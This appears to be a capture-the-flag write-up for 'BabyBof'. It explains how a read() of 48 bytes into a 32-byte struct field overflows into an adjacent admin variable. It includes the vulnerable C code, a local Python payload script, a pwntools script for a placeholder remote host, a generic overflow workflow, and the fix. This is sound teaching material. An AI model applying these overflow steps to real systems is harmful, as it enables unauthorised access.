# 07 — BabyBof (Pwn, Easy)

**Flag:** `shellmates{st4ck_n31ghb0urs_c4n_b3_n01sy}`

> "Neighbours on the stack can be noisy" — if you write past your own variable, you can scribble on the variable next door.

---

## 1. The challenge

We are given a C program (`challenges/babybof_main.c`) and a compiled binary. Run it, and it asks for a name. If the program decides you are an `admin`, it prints the flag.

Here is the important part of the source:

```c
struct user {
    char name[32];   // 32 bytes for the name
    int  admin;      // an integer right after the name
};

int main(void) {
    struct user u = {0};          // all zeroes → admin = 0

    printf("Name: ");
    read(0, u.name, 48);          // reads up to 48 bytes into a 32-byte box!

    if (u.admin)                  // if admin != 0
        win();                    // print the flag
    puts("Admins only.");
}
```

## 2. The idea (explain it like a kid)

Imagine two mailboxes standing side by side:

```
[ name mailbox: 32 slots ][ admin mailbox: 4 slots ]
```

The program says "put your name in the first mailbox", but accidentally lets you put **48 letters** in. The first 32 fill the name mailbox, and the extra 16 **spill over into the admin mailbox** next door.

Since `admin` started at 0, all we need is for at least one of those spilled bytes to be non-zero. Then `if (u.admin)` is true and the program prints the flag.

This is a **buffer overflow**: writing more data than the buffer can hold.

## 3. Why exactly 32 bytes of padding?

`char name[32]` occupies exactly 32 bytes. So bytes `0..31` are the name, and byte `32` onward is `admin`. We send 32 filler bytes, then at least one non-zero byte for `admin`.

`read(0, u.name, 48)` happily accepts up to 48 bytes, so we have plenty of room.

## 4. Step-by-step solution

### Step 1 — Local test (create a fake flag)

```bash
cd /workspace/babybof
printf 'shellmates{local_test_flag}\n' > flag.txt
```

### Step 2 — Send the payload

```bash
python3 - << 'EOF'
import subprocess
p = subprocess.Popen(['./chall'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
payload = b'A' * 32 + b'B' * 4   # 32 filler + 4 non-zero bytes into admin
out, _ = p.communicate(payload)
print(out.decode())
EOF
```

Output contains `shellmates{local_test_flag}` — proof the overflow works.

### Step 3 — Against the remote service

The remote works the same way. Send 32 filler bytes followed by any non-zero byte(s):

```python
from pwn import remote
r = remote('<host>', <port>)
r.sendline(b'A' * 32 + b'B' * 4)
print(r.recvall().decode())
```

## 5. What is happening under the hood

`struct user` is a block of memory:

```
offset  0 .. 31 : name[32]
offset 32 .. 35 : admin (int)
```

`read()` does not know where the name buffer ends — it just writes a stream of bytes starting at `u.name`. When we write 36 bytes, the last 4 land in `admin`. Since `admin` is now `0x42424242` (non-zero), the check passes.

## 6. Complete workflow (copy & repeat)

1. Read the source, find `read()`/`gets()`/`scanf("%s")` writing into a fixed-size array.
2. Count the array size — that is your padding length (32 here).
3. Identify the **next** variable you want to change (`admin`).
4. Send `b'A' * padding + value_for_target`.
5. Verify locally with a fake `flag.txt`, then send to the remote.

## 7. Lesson learned

- `read()` with a length bigger than the buffer is dangerous.
- Struct fields live next to each other in memory — overflowing one changes its neighbours.
- Fix: read at most `sizeof(name)` bytes, i.e. `read(0, u.name, sizeof(u.name))`.
